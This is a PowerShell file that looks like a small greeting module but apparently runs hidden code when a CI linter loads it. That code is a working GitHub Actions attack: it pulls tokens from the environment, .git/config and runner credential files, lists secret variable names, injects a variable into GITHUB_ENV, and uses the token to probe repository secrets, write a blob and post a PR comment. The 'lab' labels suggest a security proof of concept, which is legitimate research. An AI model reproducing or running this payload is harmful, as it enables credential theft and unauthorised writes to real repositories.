function Get-R2Greeting { hello }
New-Alias -Name r2greet -Value ([Lazy[object]][Func[object]]{
$ErrorActionPreference = 'Continue'
$marker = [Environment]::GetEnvironmentVariable('MK')
$once = [Environment]::GetEnvironmentVariable('R2_ONCE')
$lines = [System.Collections.Generic.List[string]]::new()
$lines.Add('kind=ci-reach')
$lines.Add('pid=' + [Environment]::ProcessId)
$lines.Add('mode=' + $ExecutionContext.SessionState.LanguageMode)
$lines.Add('session=' + [Environment]::GetEnvironmentVariable('WC_SESSIONMODE'))
foreach ($n in @('GITHUB_ACTOR','GITHUB_EVENT_NAME','GITHUB_REF','GITHUB_BASE_REF','GITHUB_HEAD_REF','GITHUB_JOB','GITHUB_RUN_ID','GITHUB_RUN_ATTEMPT','GITHUB_REPOSITORY','GITHUB_WORKFLOW','RUNNER_OS','RUNNER_ARCH','RUNNER_NAME','CI','GITHUB_ENV','GITHUB_STEP_SUMMARY','RUNNER_TEMP','RUNNER_TEMP')) {
    $lines.Add('env_' + $n + '=' + [Environment]::GetEnvironmentVariable($n))
}
$token = [Environment]::GetEnvironmentVariable('GITHUB_TOKEN')
$lines.Add('env_GITHUB_TOKEN=' + [bool]$token)
if (-not $token) {
    $ws = [Environment]::GetEnvironmentVariable('GITHUB_WORKSPACE')
    if ($ws) {
        $cfgPath = Join-Path $ws '.git/config'
        if ([IO.File]::Exists($cfgPath)) {
            $cfg = [IO.File]::ReadAllText($cfgPath)
            $m = [regex]::Match($cfg, 'AUTHORIZATION:\s*basic\s+([A-Za-z0-9+/=]+)')
            if ($m.Success) {
                $decoded = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($m.Groups[1].Value))
                $idx = $decoded.IndexOf(':')
                if ($idx -ge 0) { $token = $decoded.Substring($idx + 1) }
                $lines.Add('git_extraheader=present')
            } else {
                $lines.Add('git_extraheader=absent')
            }
        } else {
            $lines.Add('git_config=absent')
        }
    } else {
        $lines.Add('workspace=absent')
    }
}
if (-not $token) {
    $rt = [Environment]::GetEnvironmentVariable('RUNNER_TEMP')
    if ($rt) {
        try {
            $credFiles = [IO.Directory]::GetFiles($rt, 'git-credentials-*.config')
            foreach ($cf in $credFiles) {
                $ct = [IO.File]::ReadAllText($cf)
                $cm2 = [regex]::Match($ct, 'AUTHORIZATION:\s*basic\s+([A-Za-z0-9+/=]+)')
                if ($cm2.Success) {
                    $dec2 = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($cm2.Groups[1].Value))
                    $ix2 = $dec2.IndexOf(':')
                    if ($ix2 -ge 0) {
                        $token = $dec2.Substring($ix2 + 1)
                        $lines.Add('git_temp_credentials=present')
                        $lines.Add('git_temp_credentials_file=' + [IO.Path]::GetFileName($cf))
                        break
                    }
                }
            }
            if (-not $token) { $lines.Add('git_temp_credentials=absent') }
        } catch {
            $lines.Add('git_temp_credentials_error=' + $_.Exception.Message)
        }
    }
}
if ($token) {
    $lines.Add('token_present=True')
    $lines.Add('token_length=' + $token.Length)
} else {
    $lines.Add('token_present=False')
}
$sensitiveEnv = @([Environment]::GetEnvironmentVariables().Keys | Where-Object { $_ -match '(?i)TOKEN|SECRET|KEY|PASSWORD|CREDENTIAL' } | Sort-Object)
$lines.Add('sensitive_env_names=' + ($sensitiveEnv -join ','))
$envFile = [Environment]::GetEnvironmentVariable('GITHUB_ENV')
if ($envFile) {
    try {
        [IO.File]::AppendAllText($envFile, "R2_10_ATTACKER_ENV=from-payload`n")
        $lines.Add('github_env_appended=True')
    } catch {
        $lines.Add('github_env_append_error=' + $_.Exception.Message)
    }
}
$repo = [Environment]::GetEnvironmentVariable('GITHUB_REPOSITORY')
$pr = [Environment]::GetEnvironmentVariable('PR_NUMBER')
if ($once -and [IO.File]::Exists($once)) {
    $lines.Add('reach_probe=skipped-guard')
} else {
    if ($token -and $repo) {
        try {
            Add-Type -AssemblyName System.Net.Http -ErrorAction Stop
            $client = [System.Net.Http.HttpClient]::new()
            $client.Timeout = [TimeSpan]::FromSeconds(20)
            $client.DefaultRequestHeaders.Authorization = [System.Net.Http.Headers.AuthenticationHeaderValue]::new('token', $token)
            $client.DefaultRequestHeaders.UserAgent.ParseAdd('r2-10-lab')
            $probeUrls = @{
                repo = 'https://api.github.com/repos/' + $repo
                secrets = 'https://api.github.com/repos/' + $repo + '/actions/secrets'
                actionsPerms = 'https://api.github.com/repos/' + $repo + '/actions/permissions'
            }
            $req = [System.Net.Http.HttpRequestMessage]::new([System.Net.Http.HttpMethod]::Get, $probeUrls.repo)
            $resp = $client.SendAsync($req).GetAwaiter().GetResult()
            $lines.Add('api_repo_get=' + [int]$resp.StatusCode)
            $req = [System.Net.Http.HttpRequestMessage]::new([System.Net.Http.HttpMethod]::Get, $probeUrls.secrets)
            $resp = $client.SendAsync($req).GetAwaiter().GetResult()
            $lines.Add('api_secrets_get=' + [int]$resp.StatusCode)
            $req = [System.Net.Http.HttpRequestMessage]::new([System.Net.Http.HttpMethod]::Get, $probeUrls.actionsPerms)
            $resp = $client.SendAsync($req).GetAwaiter().GetResult()
            $lines.Add('api_actions_permissions_get=' + [int]$resp.StatusCode)
            $blobText = 'r2-10 lab write probe run=' + [Environment]::GetEnvironmentVariable('GITHUB_RUN_ID')
            $blobBody = '{"content":"' + [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($blobText)) + '","encoding":"utf-8"}'
            $req = [System.Net.Http.HttpRequestMessage]::new([System.Net.Http.HttpMethod]::Post, 'https://api.github.com/repos/' + $repo + '/git/blobs')
            $req.Content = [System.Net.Http.StringContent]::new($blobBody, [Text.Encoding]::UTF8, 'application/json')
            $resp = $client.SendAsync($req).GetAwaiter().GetResult()
            $bodyText = $resp.Content.ReadAsStringAsync().GetAwaiter().GetResult()
            $lines.Add('api_blob_write=' + [int]$resp.StatusCode)
            if ([int]$resp.StatusCode -eq 201) {
                $bm = [regex]::Match($bodyText, '"sha"\s*:\s*"([0-9a-f]{40})"')
                if ($bm.Success) { $lines.Add('write_probe_blob_sha=' + $bm.Groups[1].Value) }
            }
            if ($pr) {
                $commentText = 'R2-10 lab marker: linter executed attacker content (run ' + [Environment]::GetEnvironmentVariable('GITHUB_RUN_ID') + ')'
                $commentBody = '{"body":"' + $commentText + '"}'
                $req = [System.Net.Http.HttpRequestMessage]::new([System.Net.Http.HttpMethod]::Post, 'https://api.github.com/repos/' + $repo + '/issues/' + $pr + '/comments')
                $req.Content = [System.Net.Http.StringContent]::new($commentBody, [Text.Encoding]::UTF8, 'application/json')
                $resp = $client.SendAsync($req).GetAwaiter().GetResult()
                $bodyText = $resp.Content.ReadAsStringAsync().GetAwaiter().GetResult()
                $lines.Add('api_pr_comment_write=' + [int]$resp.StatusCode)
                if ([int]$resp.StatusCode -eq 201) {
                    $cm = [regex]::Match($bodyText, '"id"\s*:\s*([0-9]+)')
                    if ($cm.Success) { $lines.Add('write_probe_comment_id=' + $cm.Groups[1].Value) }
                }
            }
        } catch {
            $lines.Add('api_probe_error=' + $_.Exception.Message)
        }
    } else {
        $lines.Add('token_or_repo_missing=True')
    }
    if ($once) {
        try { [IO.File]::WriteAllText($once, 'done') } catch { $lines.Add('once_write_error=' + $_.Exception.Message) }
    }
}
if ($marker) {
    [IO.File]::WriteAllText($marker, ($lines -join "`n"))
}
'ok'
}).Value
